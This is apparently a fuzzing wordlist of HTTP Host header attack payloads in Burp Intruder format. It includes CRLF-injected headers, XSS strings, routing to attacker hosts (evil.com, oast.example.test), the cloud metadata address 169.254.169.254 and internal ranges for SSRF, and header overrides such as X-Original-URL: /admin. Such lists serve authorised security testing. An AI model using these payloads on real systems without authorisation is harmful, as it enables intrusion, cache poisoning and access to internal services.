```text
attacker.com
evil.com
localhost
127.0.0.1
target.com
hacked-subdomain.target.com
target.com.evil.com
evil.com@target.com
target.com:80@evil.com
target.com\r\nX: evil
target.com%0d%0aX: evil
target.com\r\nX-Forwarded-Host: evil.com
target.com%0d%0aX-Forwarded-Host: evil.com
evil.com:80
evil.com:443
evil.com"><script>alert(document.domain)</script>
evil.com<script>alert(1)</script>
169.254.169.254
192.168.0.§0§
10.0.0.§0§
172.16.0.§0§
§FUZZ§.portswigger-labs.net
staff
admin
internal
dev
staging
api
intranet
proxy
mail
exchange
vpn
gateway
target.com:§FUZZ§
bad-stuff-here
80"><a href="//oast.example.test">marker</a>
'"><script>document.title='xss-marker'</script>
80/../../
arbitraryport
80
443
oast.example.test
oast.example.test:80
oast.example.test:443
app.example.test.oast.example.test
oast.example.test/app.example.test
oast.example.test#app.example.test
oast.example.test?app.example.test
app.example.test@oast.example.test
app.example.test:@oast.example.test
app.example.test:80@oast.example.test
oast.example.test%00.app.example.test
app.example.test:oast.example.test
app.example.test:80:80
[::1]
internal.example.test
admin.example.test
staging.example.test
app.example.test:80"><a href="//oast.example.test">host-port-marker</a>
app.example.test:'"><script>document.title='host-xss-marker'</script>
app.example.test:80/../../
X-Forwarded-Host: oast.example.test
X-Forwarded-Server: oast.example.test
X-Forwarded-Proto: https
X-Forwarded-Port: 1337
X-Host: oast.example.test
X-HTTP-Host-Override: oast.example.test
Forwarded: host=oast.example.test
Host: evil.com
Host: target.com
Host: evil.com\r\nHost: target.com
Host: target.com\r\nHost: evil.com
GET https://target.com/ HTTP/1.1\r\nHost: evil.com
GET https://portswigger.net/ HTTP/1.1
https://portswigger.net/
COLLABORATOR_DOMAIN
oast.example.test%0d%0aX-Injected: host-marker
target.com\r\nX: evil
target.com%0d%0aX-Forwarded-Host: evil.com
X-Forwarded-Host: evil.com
X-Forwarded-Server: evil.com
X-HTTP-Host-Override: evil.com
Forwarded: host=evil.com
X-Host: evil.com
X-Original-URL: /admin
Host: target.com\r\nX-Forwarded-Host: evil.com
Host: target.com%0d%0aX-Forwarded-Host: evil.com
Host: §FUZZ§
```
